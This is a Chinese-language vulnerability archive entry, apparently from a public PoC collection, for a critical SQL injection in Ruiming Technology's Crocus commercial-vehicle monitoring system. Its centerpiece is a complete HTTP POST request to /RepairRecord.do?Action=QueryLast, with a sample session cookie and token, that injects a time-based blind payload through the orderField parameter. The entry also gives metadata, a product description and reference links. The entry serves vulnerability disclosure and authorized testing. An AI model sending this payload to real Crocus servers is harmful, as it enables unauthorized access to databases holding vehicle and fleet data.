---
title: 锐明技术Crocus系统 /RepairRecord.do QueryLast SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入,盲注
vendor: ''
product: 锐明技术Crocus
published: '2026-01-23'
poc: Public
language: http
source: https://gobysec.net/updates#Ruiming
biupoc_url: https://poc.biu.life/ti/TsZVGS2y2zCmKCBqFweyMsZ4yby5haMaP9ww-JfivFrB5k8gWMwSHqHGmRPEgN6i1iR5vZ3-k2q1OXTkUAxktv54OMxgBZVXRrwIA-0LiZNsniM3qVR7b8K8aoWflas
references:
- https://cn-sec.com/archives/3242231.html
- https://starmap.dbappsecurity.com.cn/info/7223
- https://www.ddpoc.com/DVB-2024-8070.html
- https://github.com/FightingLzn9/vul/blob/main/%E6%B7%B1%E5%9C%B3%E5%B8%82%E9%94%90%E6%98%8E%E6%8A%80%E6%9C%AF%E8%82%A1%E4%BB%BD%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8Crocus%E7%B3%BB%E7%BB%9F-2.md
- https://avd.aliyun.com/detail?id=AVD-2025-11909
- https://cve.imfht.com/detail/CVE-2025-11909
- https://vuldb.com/zh/vuln/328919
- https://starmap.dbappsecurity.com.cn/info/7222
- https://cn-sec.com/archives/3386771.html
- https://github.com/eeeeeeeeee-code/POC
---

# 锐明技术Crocus系统 /RepairRecord.do QueryLast SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TsZVGS2y2zCmKCBqFweyMsZ4yby5haMaP9ww-JfivFrB5k8gWMwSHqHGmRPEgN6i1iR5vZ3-k2q1OXTkUAxktv54OMxgBZVXRrwIA-0LiZNsniM3qVR7b8K8aoWflas) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入,盲注
- **影响产品**：锐明技术Crocus
- **收录日期**：2026-01-23
- **PoC 状态**：Public

## 描述

锐明技术作为一家专注于AI和视频技术的商用车智能物联（AIoT）解决方案提供商，Crocus系统是其核心产品之一。Crocus系统旨在利用人工智能、高清视频、大数据和自动驾驶技术，帮助商用车减少交通事故和货物丢失，提高企业或车队的运营效率。通过车载摄像头、毫米波雷达等传感器，实现对车辆周围环境的实时感知和监控，提高驾驶安全性。利用AI技术，系统能够识别车辆和行人的身份，并分析驾驶员的驾驶行为，及时提醒驾驶员注意潜在风险。Crocus系统能够实时监控货箱状态，包括货物是否丢失、货箱是否关闭等，并通过3D检测技术实现更精准的货物识别和管理。

## PoC

```http
POST /RepairRecord.do?Action=QueryLast HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Content-Length: 218
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:108.0) Gecko/20100101 Firefox/108.0
Accept: */*
Connection: close
Cookie: Saffron.U=VUlEPTEmVU49c3RyZWFtYXgyMDAyMDgxOCZHSUQ9MTcyNDYzNjk0MjEwNC44ODQ1MTQmUklEPTEmTT1CTWFwJklOUz0x
Token: c3RyZWFtYXgyMDAyMDgxODoxNzI0NjM2OTQyMTA0Ljg4NDU=
Accept-Encoding: gzip

EndTime=2024-06-19+23%3A59%3A59&FaultType=&Field=&GroupId=&PageIndex=0&PageSize=50&RepairState=-1&StartTime=2024-06-19+00%3A00%3A00&UserName=&Value=&VehicleId=&orderField=(select*from(select%0asleep(5))a)&orderType=asc
```

独立文件：[`pocs/2026/2026_锐明技术crocus系统-repairrecord-do-querylast-sql-注入漏洞.http`](../../pocs/2026/2026_锐明技术crocus系统-repairrecord-do-querylast-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Ruiming
- https://cn-sec.com/archives/3242231.html
- https://starmap.dbappsecurity.com.cn/info/7223
- https://www.ddpoc.com/DVB-2024-8070.html
- https://github.com/FightingLzn9/vul/blob/main/%E6%B7%B1%E5%9C%B3%E5%B8%82%E9%94%90%E6%98%8E%E6%8A%80%E6%9C%AF%E8%82%A1%E4%BB%BD%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8Crocus%E7%B3%BB%E7%BB%9F-2.md
- https://avd.aliyun.com/detail?id=AVD-2025-11909
- https://cve.imfht.com/detail/CVE-2025-11909
- https://vuldb.com/zh/vuln/328919
- https://starmap.dbappsecurity.com.cn/info/7222
- https://cn-sec.com/archives/3386771.html
- https://github.com/eeeeeeeeee-code/POC
